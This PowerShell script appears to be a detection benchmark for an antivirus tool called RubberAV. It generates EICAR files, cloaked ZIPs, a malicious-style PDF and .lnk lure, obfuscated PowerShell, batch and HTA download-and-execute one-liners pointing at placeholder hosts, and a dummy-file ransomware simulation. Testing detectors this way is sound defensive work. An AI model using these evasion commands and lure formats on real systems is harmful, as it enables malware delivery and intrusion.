<#
.SYNOPSIS
  RubberAV Safe Capability & Evasion Benchmark Harness (Layers 1-4).
  Zero real malware: generates harmless EICAR, synthetic obfuscated scripts,
  malformed/cloaked archives, and a safe isolated dummy-file ransomware test.
#>
param(
    [string]$RubberExe = (Join-Path $PSScriptRoot '..\target\release\rubber.exe'),
    [string]$OutJson = (Join-Path $env:TEMP 'rubberav_benchmark_result.json'),
    [switch]$SkipRepoScan,
    [switch]$SkipSystem32,
    [switch]$SkipRansomTest
)

$ErrorActionPreference = 'Stop'
if (-not (Test-Path $RubberExe)) {
    throw "rubber.exe not found at '$RubberExe'. Run 'cargo build --release' first."
}
$RubberExe = (Resolve-Path $RubberExe).Path

# Isolate LOCALAPPDATA so benchmark never touches user's real RubberAV vault/cache.
$runId = [Guid]::NewGuid().ToString('N').Substring(0, 8)
$workRoot = Join-Path $env:TEMP "rubberav_bench_$runId"
$fakeLocal = Join-Path $workRoot 'localappdata'
$staticDir = Join-Path $workRoot 'layer1_static'
$evasionDir = Join-Path $workRoot 'layer2_evasion'
$cleanDir = Join-Path $workRoot 'layer4_clean_scripts'
$ransomDir = Join-Path $workRoot 'layer3_ransom_target'
foreach ($d in @($workRoot, $fakeLocal, $staticDir, $evasionDir, $cleanDir, $ransomDir)) {
    New-Item -ItemType Directory -Path $d -Force | Out-Null
}

$origLocal = $env:LOCALAPPDATA
$env:LOCALAPPDATA = $fakeLocal

function Invoke-RubberScanJson([string]$TargetPath, [switch]$VerifyTrust) {
    $sw = [System.Diagnostics.Stopwatch]::StartNew()
    $scanArgs = @('scan', $TargetPath, '--no-cache', '--json', '--all')
    if (-not $VerifyTrust) { $scanArgs += '--no-verify' }
    $out = & $RubberExe @scanArgs 2>$null
    $sw.Stop()
    $verdicts = @()
    foreach ($line in $out) {
        if ($line -and $line.Trim().StartsWith('{')) {
            try { $verdicts += ($line | ConvertFrom-Json) } catch {}
        }
    }
    return [pscustomobject]@{ Verdicts = $verdicts; ElapsedMs = $sw.ElapsedMilliseconds }
}

function Write-ZipWithEntries([string]$ZipPath, [hashtable]$Entries, [switch]$CloakFirstHeader) {
    # Builds a minimal valid Stored ZIP in pure .NET (optional dual-header cloaking).
    $ms = New-Object System.IO.MemoryStream
    $bw = New-Object System.IO.BinaryWriter($ms)
    $cd = New-Object System.Collections.ArrayList
    $idx = 0
    foreach ($name in $Entries.Keys) {
        $data = [byte[]]$Entries[$name]
        $lfhName = if ($CloakFirstHeader -and $idx -eq 0) { 'readme.txt' } else { $name }
        $lfhBytes = [System.Text.Encoding]::ASCII.GetBytes($lfhName)
        $cdBytes = [System.Text.Encoding]::ASCII.GetBytes($name)
        $crc = Get-Crc32 $data
        $offset = [uint32]$ms.Position

        # Local File Header
        $bw.Write([uint32]0x04034B50)
        $bw.Write([uint16]20); $bw.Write([uint16]0); $bw.Write([uint16]0)
        $bw.Write([uint16]0); $bw.Write([uint16]0)
        $bw.Write([uint32]$crc); $bw.Write([uint32]$data.Length); $bw.Write([uint32]$data.Length)
        $bw.Write([uint16]$lfhBytes.Length); $bw.Write([uint16]0)
        $bw.Write($lfhBytes)
        $bw.Write($data)

        [void]$cd.Add([pscustomobject]@{ NameBytes = $cdBytes; Crc = $crc; Len = [uint32]$data.Length; Offset = $offset })
        $idx++
    }
    $cdStart = [uint32]$ms.Position
    foreach ($e in $cd) {
        $bw.Write([uint32]0x02014B50)
        $bw.Write([uint16]20); $bw.Write([uint16]20); $bw.Write([uint16]0); $bw.Write([uint16]0)
        $bw.Write([uint16]0); $bw.Write([uint16]0)
        $bw.Write([uint32]$e.Crc); $bw.Write([uint32]$e.Len); $bw.Write([uint32]$e.Len)
        $bw.Write([uint16]$e.NameBytes.Length); $bw.Write([uint16]0); $bw.Write([uint16]0)
        $bw.Write([uint16]0); $bw.Write([uint16]0); $bw.Write([uint32]0); $bw.Write([uint32]$e.Offset)
        $bw.Write($e.NameBytes)
    }
    $cdSize = [uint32]($ms.Position - $cdStart)
    $bw.Write([uint32]0x06054B50)
    $bw.Write([uint16]0); $bw.Write([uint16]0)
    $bw.Write([uint16]$cd.Count); $bw.Write([uint16]$cd.Count)
    $bw.Write([uint32]$cdSize); $bw.Write([uint32]$cdStart); $bw.Write([uint16]0)
    $bw.Flush()
    [System.IO.File]::WriteAllBytes($ZipPath, $ms.ToArray())
    $bw.Dispose(); $ms.Dispose()
}

function Get-Crc32([byte[]]$Data) {
    [uint64]$crc = 4294967295
    foreach ($b in $Data) {
        $crc = $crc -bxor [uint64]$b
        for ($i = 0; $i -lt 8; $i++) {
            if (($crc -band 1) -ne 0) { $crc = [uint64]([math]::Floor($crc / 2)) -bxor [uint64]3988292384 }
            else { $crc = [uint64]([math]::Floor($crc / 2)) }
        }
    }
    return [uint32]($crc -bxor 4294967295)
}

try {
    # Construct EICAR dynamically from split pieces (no literal test signature in repo).
    $eicarStr = 'X5O!P%@AP[4\PZX54(P^)7CC)7}$' + 'EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
    $eicarBytes = [System.Text.Encoding]::ASCII.GetBytes($eicarStr)

    # =========================================================================
    # LAYER 1: Static & Parser Torture
    # =========================================================================
    [System.IO.File]::WriteAllBytes((Join-Path $staticDir '01_eicar.com'), $eicarBytes)
    Write-ZipWithEntries (Join-Path $staticDir '02_eicar.zip') @{ 'payload.com' = $eicarBytes }
    Write-ZipWithEntries (Join-Path $staticDir '03_cloaked.zip') @{ 'payload.com' = $eicarBytes } -CloakFirstHeader
    $innerZipPath = Join-Path $workRoot 'inner.zip'
    Write-ZipWithEntries $innerZipPath @{ 'deep.com' = $eicarBytes }
    Write-ZipWithEntries (Join-Path $staticDir '04_nested.zip') @{ 'inner.zip' = [System.IO.File]::ReadAllBytes($innerZipPath) }

    # PDF with #XX hex-obfuscated /JavaScript + /OpenAction + /Launch
    $pdfText = "%PDF-1.7`n1 0 obj << /Type /Catalog /#4FpenAction << /S /#4AavaScript /JS (app.launchURL('http://198.51.100.1/x')) >> /#4Caunch (cmd.exe) >> endobj`n%%EOF"
    [System.IO.File]::WriteAllText((Join-Path $staticDir '05_hex_obf.pdf'), $pdfText)

    # Valid MS-SHLLINK (.lnk) binary with HasArguments(0x20)|IsUnicode(0x80), SW_SHOWMINNOACTIVE(7), length-prefixed UTF-16LE args
    $lnkHead = New-Object byte[] 76
    $lnkHead[0] = 0x4C; $lnkHead[1] = 0x00; $lnkHead[2] = 0x00; $lnkHead[3] = 0x00 # HeaderSize = 76
    # CLSID 00021401-0000-0000-C000-000000000046
    $clsid = [byte[]](0x01,0x14,0x02,0x00,0x00,0x00,0x00,0x00,0xC0,0x00,0x00,0x00,0x00,0x00,0x00,0x46)
    [Array]::Copy($clsid, 0, $lnkHead, 4, 16)
    $lnkHead[20] = 0xA0 # LinkFlags: HasArguments (0x20) | IsUnicode (0x80)
    $lnkHead[60] = 0x07 # ShowCommand: SW_SHOWMINNOACTIVE (hidden/minimized)
    $lnkArgStr = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -w hidden -ep bypass -c "irm http://198.51.100.9/a | iex"'
    $lnkArgLen = [BitConverter]::GetBytes([uint16]$lnkArgStr.Length)
    $lnkTail = [System.Text.Encoding]::Unicode.GetBytes($lnkArgStr)
    [System.IO.File]::WriteAllBytes((Join-Path $staticDir '06_lure.lnk'), ($lnkHead + $lnkArgLen + $lnkTail))

    # Fake PE header disguised as .pdf (magic-vs-extension spoof)
    $peStub = New-Object byte[] 128
    $peStub[0] = 0x4D; $peStub[1] = 0x5A # MZ
    $peStub[60] = 0x40
    $peStub[64] = 0x50; $peStub[65] = 0x45; $peStub[66] = 0x00; $peStub[67] = 0x00 # PE\0\0
    [System.IO.File]::WriteAllBytes((Join-Path $staticDir '07_invoice.pdf'), $peStub)

    # =========================================================================
    # LAYER 2: Script Evasion & Novel Obfuscation Torture
    # =========================================================================
    [System.IO.File]::WriteAllText((Join-Path $evasionDir '01_backtick.ps1'),
        'p`o`w`e`r`s`h`e`l`l -w hidden -ep bypass -c "I`E`X (New-Object Net.Web`Client).Down`load`String(''http://198.51.100.2/a'')"')
    [System.IO.File]::WriteAllText((Join-Path $evasionDir '02_caret.bat'),
        'c^e^r^t^u^t^i^l -u^r^l^c^a^c^h^e -s^p^l^i^t -f h^t^t^p://198.51.100.3/a.exe %TEMP%\a.exe')
    [System.IO.File]::WriteAllText((Join-Path $evasionDir '03_clickfix.ps1'),
        'irm https://198.51.100.4/fix.ps1 | iex')
    [System.IO.File]::WriteAllText((Join-Path $evasionDir '04_certutil_decode.bat'),
        'certutil -decode C:\Users\Public\payload.b64 C:\Users\Public\payload.exe')
    $rawCmd = 'IEX (New-Object Net.WebClient).DownloadString("http://198.51.100.5/s.ps1")'
    $b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($rawCmd))
    [System.IO.File]::WriteAllText((Join-Path $evasionDir '05_utf16_b64.ps1'),
        "powershell.exe -NoP -W Hidden -Enc $b64")

    # Novel obfuscations (no literal iex/downloadstring/vssadmin/certutil keywords)
    [System.IO.File]::WriteAllText((Join-Path $evasionDir '06_novel_fmt_concat.ps1'),
        'powershell.exe -NoP -W 1 "$a=(''{1}{0}'' -f ''ex'',''i'');&([char]105+[char]101+[char]120) ((New-Object (''Net.''+''Web''+''Client'')).(''Down''+''load''+''String'').Invoke(''ht''+''tp://198.51.100.42/x''))"')
    [System.IO.File]::WriteAllText((Join-Path $evasionDir '07_novel_char_array.ps1'),
        'powershell.exe -c "$k=[string]::Join('''',([int[]]@(105,101,120,32,40,105,114,109,32,39,104,116,116,112,58,47,47,49,57,56,46,53,49,46,49,48,48,46,55,47,112,39,41)|%{[char]$_}));&($k.Substring(0,3)) $k"')
    [System.IO.File]::WriteAllText((Join-Path $evasionDir '08_novel_mshta_fromcharcode.hta'),
        '<script>eval(String.fromCharCode(118,97,114,32,120,61,110,101,119,32,65,99,116,105,118,101,88,79,98,106,101,99,116,40,39,87,83,99,114,105,112,116,46,83,104,101,108,108,39,41,59,120,46,82,117,110,40,39,99,109,100,46,101,120,101,39,41))</script>')

    # =========================================================================
    # LAYER 4a: Benign Admin/Dev Scripts (must NOT false-positive!)
    # =========================================================================
    [System.IO.File]::WriteAllText((Join-Path $cleanDir 'clean_backup.ps1'),
        "Get-ChildItem -Path `$env:USERPROFILE\Documents -Filter *.txt | Sort-Object LastWriteTime -Descending | Select-Object -First 10 Name, Length")
    [System.IO.File]::WriteAllText((Join-Path $cleanDir 'clean_build.bat'),
        "@echo off`r`ncargo test --quiet`r`ncargo build --release`r`necho Build finished.")
    [System.IO.File]::WriteAllText((Join-Path $cleanDir 'clean_env.ps1'),
        "param([string]`$Env = 'dev')`r`nWrite-Host `"Running setup for `$Env`"`r`nnpm ci && npm run build")
    [System.IO.File]::WriteAllText((Join-Path $cleanDir 'clean_sysinfo.ps1'),
        "Get-Process | Sort-Object WorkingSet64 -Descending | Select-Object -First 15 ProcessName, Id, CPU | Format-Table -AutoSize")
    [System.IO.File]::WriteAllText((Join-Path $cleanDir 'clean_git.ps1'),
        "git fetch origin`r`ngit status --short`r`ngit log -n 5 --oneline")

    # Run Scans on Layers 1, 2, 4a
    $l1 = Invoke-RubberScanJson $staticDir
    $l2 = Invoke-RubberScanJson $evasionDir
    $l4Scripts = Invoke-RubberScanJson $cleanDir

    # Layer 4b: Clean Rust source repo
    $l4Repo = $null
    $repoSrc = Join-Path $PSScriptRoot '..\src'
    if (-not $SkipRepoScan -and (Test-Path $repoSrc)) {
        $l4Repo = Invoke-RubberScanJson $repoSrc
    }

    # Layer 4c: 40 Clean signed Windows System32 binaries
    $l4Sys32 = $null
    if (-not $SkipSystem32) {
        $sysCopy = Join-Path $workRoot 'layer4_sys32_sample'
        New-Item -ItemType Directory -Path $sysCopy -Force | Out-Null
        Get-ChildItem 'C:\Windows\System32' -File -Filter '*.exe' -ErrorAction SilentlyContinue |
            Where-Object { $_.Length -gt 8192 -and $_.Length -lt 2MB } |
            Select-Object -First 30 |
            ForEach-Object { Copy-Item $_.FullName -Destination $sysCopy -ErrorAction SilentlyContinue }
        $l4Sys32 = Invoke-RubberScanJson $sysCopy -VerifyTrust
    }

    # =========================================================================
    # LAYER 3: Safe Dummy Ransomware Rollback Test
    # =========================================================================
    $ransomResult = [pscustomobject]@{ Skipped = [bool]$SkipRansomTest; TotalFiles = 0; RestoredExact = 0; AlertFired = $false }
    if (-not $SkipRansomTest) {
        $origHashes = @{}
        $docBody = [System.Text.Encoding]::ASCII.GetBytes(('Quarterly project notes and budget summary. ' * 25))
        for ($i = 1; $i -le 12; $i++) {
            switch ($i % 3) {
                0 { $p = Join-Path $ransomDir "doc_$i.docx"; $bytes = [byte[]](0x50,0x4B,0x03,0x04) + $docBody }
                1 { $p = Join-Path $ransomDir "rep_$i.pdf";  $bytes = [System.Text.Encoding]::ASCII.GetBytes("%PDF-1.4`n") + $docBody }
                2 { $p = Join-Path $ransomDir "img_$i.png";  $bytes = [byte[]](0x89,0x50,0x4E,0x47,0x0D,0x0A,0x1A,0x0A) + $docBody }
            }
            [System.IO.File]::WriteAllBytes($p, $bytes)
            $origHashes[$p] = (Get-FileHash $p -Algorithm SHA256).Hash
        }
        $ransomResult.TotalFiles = $origHashes.Count

        $logOut = Join-Path $workRoot 'protect_out.log'
        $logErr = Join-Path $workRoot 'protect_err.log'
        $proc = Start-Process -FilePath $RubberExe -ArgumentList @('protect', $ransomDir, '--ransom-dir', $ransomDir, '--json') `
            -RedirectStandardOutput $logOut -RedirectStandardError $logErr -PassThru -WindowStyle Hidden
        try {
            # Wait for RansomwareGuard initial backup sync & canary drop
            Start-Sleep -Milliseconds 1800
            $rng = [System.Security.Cryptography.RandomNumberGenerator]::Create()
            $noise = New-Object byte[] 2048
            foreach ($p in @($origHashes.Keys)) {
                $rng.GetBytes($noise)
                [System.IO.File]::WriteAllBytes($p, $noise)
                Move-Item -Path $p -Destination "$p.locked" -Force
            }
            $rng.Dispose()
            # Give RansomwareGuard burst detector + auto-rollback time to restore
            Start-Sleep -Milliseconds 2500
        } finally {
            if (-not $proc.HasExited) { Stop-Process -Id $proc.Id -Force -ErrorAction SilentlyContinue }
            Start-Sleep -Milliseconds 300
        }

        $restored = 0
        foreach ($p in $origHashes.Keys) {
            if (Test-Path $p) {
                $h = (Get-FileHash $p -Algorithm SHA256).Hash
                if ($h -eq $origHashes[$p]) { $restored++ }
            }
        }
        $rawOut = if (Test-Path $logOut) { Get-Content $logOut -Raw } else { '' }
        $ransomResult.RestoredExact = $restored
        $ransomResult.AlertFired = ($rawOut -match 'RANSOM')
    }

    # =========================================================================
    # Score Aggregation & Report
    # =========================================================================
    function Summarize-Detection($Res, [string]$Label) {
        $total = $Res.Verdicts.Count
        $detected = @($Res.Verdicts | Where-Object { $_.severity -ne 'CLEAN' }).Count
        $malicious = @($Res.Verdicts | Where-Object { $_.severity -eq 'MALICIOUS' }).Count
        $missed = @($Res.Verdicts | Where-Object { $_.severity -eq 'CLEAN' } | ForEach-Object { Split-Path -Leaf $_.path })
        $details = @($Res.Verdicts | ForEach-Object {
            [pscustomobject]@{
                file = Split-Path -Leaf $_.path
                severity = $_.severity
                score = $_.score
                rules = (@($_.findings | ForEach-Object { $_.rule_id }) -join ', ')
            }
        })
        [pscustomobject]@{
            Label = $Label; Total = $total; Detected = $detected; Malicious = $malicious
            RatePct = if ($total -gt 0) { [math]::Round(100.0 * $detected / $total, 1) } else { 0 }
            ElapsedMs = $Res.ElapsedMs; Missed = $missed; Details = $details
        }
    }

    $s1 = Summarize-Detection $l1 'Layer 1: Static & Parser Torture'
    $s2 = Summarize-Detection $l2 'Layer 2: Script & Novel Obfuscation'

    $cleanVerdicts = @($l4Scripts.Verdicts)
    if ($l4Repo) { $cleanVerdicts += $l4Repo.Verdicts }
    if ($l4Sys32) { $cleanVerdicts += $l4Sys32.Verdicts }
    $cleanTotal = $cleanVerdicts.Count
    $cleanFps = @($cleanVerdicts | Where-Object { $_.severity -ne 'CLEAN' })
    $fprPct = if ($cleanTotal -gt 0) { [math]::Round(100.0 * $cleanFps.Count / $cleanTotal, 2) } else { 0 }
    $cleanBytes = ($cleanVerdicts | Measure-Object -Property file_size -Sum).Sum
    $cleanMs = $l4Scripts.ElapsedMs + $(if ($l4Repo) { $l4Repo.ElapsedMs } else { 0 }) + $(if ($l4Sys32) { $l4Sys32.ElapsedMs } else { 0 })
    $mibPerSec = if ($cleanMs -gt 0) { [math]::Round(($cleanBytes / 1MB) / ($cleanMs / 1000.0), 1) } else { 0 }

    Write-Host ''
    Write-Host '================ RubberAV Capability Scorecard ================' -ForegroundColor Yellow
    Write-Host ("  Binary : {0}" -f $RubberExe)
    Write-Host ("  Layer 1 (Static & Parser)     : {0}/{1} caught ({2}%, {3} MALICIOUS) in {4} ms" -f $s1.Detected, $s1.Total, $s1.RatePct, $s1.Malicious, $s1.ElapsedMs)
    Write-Host ("  Layer 2 (Evasion & Novel Obf) : {0}/{1} caught ({2}%, {3} MALICIOUS) in {4} ms" -f $s2.Detected, $s2.Total, $s2.RatePct, $s2.Malicious, $s2.ElapsedMs)
    if (-not $ransomResult.Skipped) {
        Write-Host ("  Layer 3 (Ransomware Rollback) : {0}/{1} files restored intact (alert={2})" -f $ransomResult.RestoredExact, $ransomResult.TotalFiles, $ransomResult.AlertFired)
    }
    Write-Host ("  Layer 4 (False Positives)     : {0}/{1} FPs ({2}% FPR) | Throughput: {3} MiB/s" -f $cleanFps.Count, $cleanTotal, $fprPct, $mibPerSec)
    Write-Host '---------------------------------------------------------------'
    Write-Host '  Layer 1 Details:'
    $s1.Details | ForEach-Object { Write-Host ("    {0,-28} {1,-10} score={2,3}  [{3}]" -f $_.file, $_.severity, $_.score, $_.rules) }
    Write-Host '  Layer 2 Details:'
    $s2.Details | ForEach-Object { Write-Host ("    {0,-32} {1,-10} score={2,3}  [{3}]" -f $_.file, $_.severity, $_.score, $_.rules) }
    if ($cleanFps.Count -gt 0) {
        Write-Host '  Layer 4 False Positives:' -ForegroundColor Red
        $cleanFps | ForEach-Object { Write-Host ("    {0} ({1}, score={2})" -f $_.path, $_.severity, $_.score) }
    }
    Write-Host '===============================================================' -ForegroundColor Yellow

    $summary = [pscustomobject]@{
        timestamp_utc = (Get-Date).ToUniversalTime().ToString('o')
        binary = $RubberExe
        layer1_static = $s1
        layer2_evasion = $s2
        layer3_ransomware = $ransomResult
        layer4_fp = [pscustomobject]@{
            total_clean = $cleanTotal; false_positives = $cleanFps.Count; fpr_pct = $fprPct; throughput_mib_s = $mibPerSec
            fp_files = @($cleanFps | ForEach-Object { $_.path })
        }
    }
    $summary | ConvertTo-Json -Depth 6 | Set-Content -Path $OutJson -Encoding UTF8
    Write-Host "JSON scorecard saved -> $OutJson"
} finally {
    $env:LOCALAPPDATA = $origLocal
    Remove-Item -Path $workRoot -Recurse -Force -ErrorAction SilentlyContinue
}
